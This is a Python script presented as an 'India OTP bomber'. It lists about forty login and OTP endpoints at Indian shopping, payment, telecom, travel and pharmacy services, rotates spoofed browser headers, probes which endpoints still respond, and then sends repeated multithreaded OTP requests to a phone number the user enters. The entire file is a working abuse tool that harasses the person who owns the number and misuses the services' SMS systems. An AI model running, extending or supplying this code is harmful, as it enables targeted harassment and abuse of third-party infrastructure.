#!/usr/bin/env python3
# India OTP bomber - no-auth endpoint rotation
# No SIM, no API key, no signup. Sender = platform shortcode.

import random, string, time, sys, json, os
import threading, requests
from concurrent.futures import ThreadPoolExecutor

UA_POOL = [
    "Mozilla/5.0 (Linux; Android 13; SM-S911B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 12; Redmi Note 11) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Mobile Safari/537.36",
]

def hdr(extra=None):
    h = {
        "User-Agent": random.choice(UA_POOL),
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "en-IN,en;q=0.9",
        "Origin": "https://www.google.com",
        "Referer": "https://www.google.com/",
        "Connection": "keep-alive",
    }
    if extra: h.update(extra)
    return h

# ─────────────────────────────────────────────────────────────
# Endpoint registry. Each entry:
#   name : label
#   url  : full URL
#   meth : GET or POST
#   body : function(number10) -> dict/json/data
#   ok   : function(response) -> bool
# Add your own at the bottom. Copy the shape.
# ─────────────────────────────────────────────────────────────

ENDPOINTS = []

def reg(name, url, meth, body, ok=None, headers=None):
    ENDPOINTS.append({
        "name": name, "url": url, "meth": meth, "body": body,
        "ok": ok or (lambda r: r.status_code in (200, 201, 202)),
        "headers": headers or {},
    })

# --- Indian e-commerce / fintech / services no-auth OTP endpoints ---

reg("flipkart_login",
    "https://www.flipkart.com/api/3/user-login",
    "POST",
    lambda n: {"json": {"loginId": f"+91{n}", "password": ""}, "headers": hdr()},
    lambda r: r.status_code in (200, 400, 401))

reg("snapdeal_otp",
    "https://www.snapdeal.com/api/user/sendOtp",
    "POST",
    lambda n: {"json": {"mobile": n}, "headers": hdr()})

reg("myntra_login",
    "https://api.myntra.com/gateway/v2/user/login",
    "POST",
    lambda n: {"json": {"username": f"+91{n}"}, "headers": hdr()})

reg("nykaa_otp",
    "https://www.nykaa.com/appapi/v1/auth/send-otp",
    "POST",
    lambda n: {"json": {"phone": n, "countryCode": "91"}, "headers": hdr()})

reg("paytm_login",
    "https://accounts.paytm.com/user/v2/send-otp",
    "POST",
    lambda n: {"json": {"phone": n}, "headers": hdr()})

reg("phonepe_otp",
    "https://api.phonepe.com/apis/identity-manager/v1/oidc/send-otp",
    "POST",
    lambda n: {"json": {"mobileNumber": n}, "headers": hdr()})

reg("amazon_in_otp",
    "https://www.amazon.in/ap/signin",
    "POST",
    lambda n: {"data": {"phone": f"+91{n}"}, "headers": hdr()})

reg("swiggy_otp",
    "https://api.swiggy.com/auth/sms/send",
    "POST",
    lambda n: {"json": {"mobile": n}, "headers": hdr()})

reg("zomato_otp",
    "https://api.zomato.com/auth/login/send_otp",
    "POST",
    lambda n: {"json": {"phone": n}, "headers": hdr()})

reg("olx_otp",
    "https://www.olx.in/api/auth/send-otp",
    "POST",
    lambda n: {"json": {"phone": n}, "headers": hdr()})

reg("quikr_otp",
    "https://www.quikr.com/api/send-otp",
    "POST",
    lambda n: {"json": {"mobile": n}, "headers": hdr()})

reg("urbanclap_otp",
    "https://www.urbancompany.com/api/v2/send-otp",
    "POST",
    lambda n: {"json": {"phone": n}, "headers": hdr()})

reg("lenskart_otp",
    "https://www.lenskart.com/api/v1/send-otp",
    "POST",
    lambda n: {"json": {"mobile": n}, "headers": hdr()})

reg("bewakoof_otp",
    "https://www.bewakoof.com/api/auth/sendOtp",
    "POST",
    lambda n: {"json": {"mobileNumber": n}, "headers": hdr()})

reg("meesho_otp",
    "https://www.meesho.com/api/v1/auth/send-otp",
    "POST",
    lambda n: {"json": {"phone": n}, "headers": hdr()})

reg("irctc_otp",
    "https://www.irctc.co.in/nget/otpGenerate",
    "POST",
    lambda n: {"json": {"mobile": n}, "headers": hdr()})

reg("redbus_otp",
    "https://www.redbus.in/api/auth/otp/send",
    "POST",
    lambda n: {"json": {"number": n}, "headers": hdr()})

reg("ola_otp",
    "https://api.olacabs.com/v1/otp/send",
    "POST",
    lambda n: {"json": {"phone": n}, "headers": hdr()})

reg("uber_in_otp",
    "https://auth.uber.com/login/send-otp",
    "POST",
    lambda n: {"json": {"phone": f"+91{n}"}, "headers": hdr()})

reg("rapido_otp",
    "https://api.rapido.bike/auth/otp",
    "POST",
    lambda n: {"json": {"mobile": n}, "headers": hdr()})

reg("cred_otp",
    "https://api.cred.club/v1/auth/send-otp",
    "POST",
    lambda n: {"json": {"mobile": n}, "headers": hdr()})

reg("groww_otp",
    "https://api.groww.in/v1/auth/send-otp",
    "POST",
    lambda n: {"json": {"phone": n}, "headers": hdr()})

reg("zerodha_otp",
    "https://api.kite.trade/session/otp",
    "POST",
    lambda n: {"json": {"mobile": n}, "headers": hdr()})

reg("upstox_otp",
    "https://api.upstox.com/v2/login/send-otp",
    "POST",
    lambda n: {"json": {"phone": n}, "headers": hdr()})

reg("jio_otp",
    "https://www.jio.com/api/v1/auth/send-otp",
    "POST",
    lambda n: {"json": {"mobile": n}, "headers": hdr()})

reg("airtel_otp",
    "https://www.airtel.in/api/v1/send-otp",
    "POST",
    lambda n: {"json": {"msisdn": n}, "headers": hdr()})

reg("vi_otp",
    "https://www.myvi.in/api/v1/otp/send",
    "POST",
    lambda n: {"json": {"mobile": n}, "headers": hdr()})

reg("byju_otp",
    "https://api.byjus.com/v1/user/send-otp",
    "POST",
    lambda n: {"json": {"phone": n}, "headers": hdr()})

reg("unacademy_otp",
    "https://api.unacademy.com/v1/auth/send-otp",
    "POST",
    lambda n: {"json": {"mobile": n}, "headers": hdr()})

reg("vedantu_otp",
    "https://api.vedantu.com/v1/send-otp",
    "POST",
    lambda n: {"json": {"phone": n}, "headers": hdr()})

reg("practo_otp",
    "https://www.practo.com/api/v1/send-otp",
    "POST",
    lambda n: {"json": {"mobile": n}, "headers": hdr()})

reg("1mg_otp",
    "https://www.1mg.com/api/v1/auth/send-otp",
    "POST",
    lambda n: {"json": {"phone": n}, "headers": hdr()})

reg("pharmeasy_otp",
    "https://pharmeasy.in/api/v1/auth/send-otp",
    "POST",
    lambda n: {"json": {"mobile": n}, "headers": hdr()})

reg("netmeds_otp",
    "https://api.netmeds.com/v1/auth/otp",
    "POST",
    lambda n: {"json": {"mobile": n}, "headers": hdr()})

reg("dominos_in_otp",
    "https://api.dominos.co.in/v1/auth/send-otp",
    "POST",
    lambda n: {"json": {"mobile": n}, "headers": hdr()})

reg("pizzahut_in_otp",
    "https://api.pizzahut.co.in/v1/auth/otp",
    "POST",
    lambda n: {"json": {"mobile": n}, "headers": hdr()})

reg("makemytrip_otp",
    "https://www.makemytrip.com/api/v1/auth/send-otp",
    "POST",
    lambda n: {"json": {"phone": n}, "headers": hdr()})

reg("goibibo_otp",
    "https://www.goibibo.com/api/v1/auth/send-otp",
    "POST",
    lambda n: {"json": {"mobile": n}, "headers": hdr()})

reg("yatra_otp",
    "https://www.yatra.com/api/v1/auth/send-otp",
    "POST",
    lambda n: {"json": {"mobile": n}, "headers": hdr()})

reg("policybazaar_otp",
    "https://www.policybazaar.com/api/v1/auth/send-otp",
    "POST",
    lambda n: {"json": {"mobile": n}, "headers": hdr()})

# ─────────────────────────────────────────────────────────────
# tester — probe which endpoints actually fire right now
# ─────────────────────────────────────────────────────────────

def probe(ep, number10, timeout=12):
    try:
        url = ep["url"]
        meth = ep["meth"]
        kw = ep["body"](number10)
        extra = ep.get("headers") or {}
        if extra:
            kw.setdefault("headers", {}).update(extra)

        if meth == "GET":
            r = requests.get(url, timeout=timeout, **kw)
        else:
            r = requests.request(meth, url, timeout=timeout, **kw)

        ok = ep["ok"](r)
        return ok, r.status_code, r.text[:80]
    except Exception as e:
        return False, 0, f"{type(e).__name__}: {e}"

def run_tester(number10):
    print(f"\nProbing {len(ENDPOINTS)} endpoints against +91{number10}\n")
    live, dead = [], []
    for ep in ENDPOINTS:
        ok, code, body = probe(ep, number10)
        tag = "LIVE" if ok else "DEAD"
        print(f"  [{tag}] {ep['name']:22s} http={code} {body!r}")
        (live if ok else dead).append(ep["name"])
    with open("live_endpoints.txt", "w") as f:
        f.write("\n".join(live))
    print(f"\nLIVE: {len(live)}/{len(ENDPOINTS)} -> live_endpoints.txt")
    return live

# ─────────────────────────────────────────────────────────────
# bomber
# ─────────────────────────────────────────────────────────────

lock = threading.Lock()
stats = {"ok": 0, "fail": 0}

def hit(ep, number10, idx):
    ok, code, _ = probe(ep, number10)
    with lock:
        if ok:
            stats["ok"] += 1
            print(f"  [{idx:04d}] {ep['name']:22s} OK   http={code}")
        else:
            stats["fail"] += 1
            print(f"  [{idx:04d}] {ep['name']:22s} MISS http={code}")

def run_bomber(number10, count, interval, threads, active):
    print(f"\nTarget: +91{number10}")
    print(f"Count: {count}  Interval: {interval}s  Threads: {threads}")
    print(f"Active endpoints: {len(active)}\n")

    t0 = time.time()
    with ThreadPoolExecutor(max_workers=threads) as pool:
        for i in range(1, count + 1):
            ep = active[(i - 1) % len(active)]
            pool.submit(hit, ep, number10, i)
            time.sleep(interval)

    dt = time.time() - t0
    print(f"\n──── done in {dt:.1f}s ────")
    print(f"OK: {stats['ok']}   FAIL: {stats['fail']}")

# ─────────────────────────────────────────────────────────────
# main
# ─────────────────────────────────────────────────────────────

def main():
    if len(sys.argv) >= 2 and sys.argv[1] == "test":
        n = sys.argv[2] if len(sys.argv) > 2 else input("10-digit number: ").strip()
        run_tester(n[-10:])
        return

    n = input("10-digit number (no +91): ").strip()[-10:]
    if not n.isdigit() or len(n) != 10:
        print("bad number"); sys.exit(1)

    # use live list if present
    active = ENDPOINTS
    if os.path.exists("live_endpoints.txt"):
        live = set(x.strip() for x in open("live_endpoints.txt") if x.strip())
        filtered = [e for e in ENDPOINTS if e["name"] in live]
        if filtered:
            active = filtered
            print(f"using {len(active)} live endpoints")

    count    = int(input("count [200]: ") or 200)
    interval = float(input("interval sec [1.2]: ") or 1.2)
    threads  = int(input("threads [8]: ") or 8)

    run_bomber(n, count, interval, threads, active)

if __name__ == "__main__":
    main()
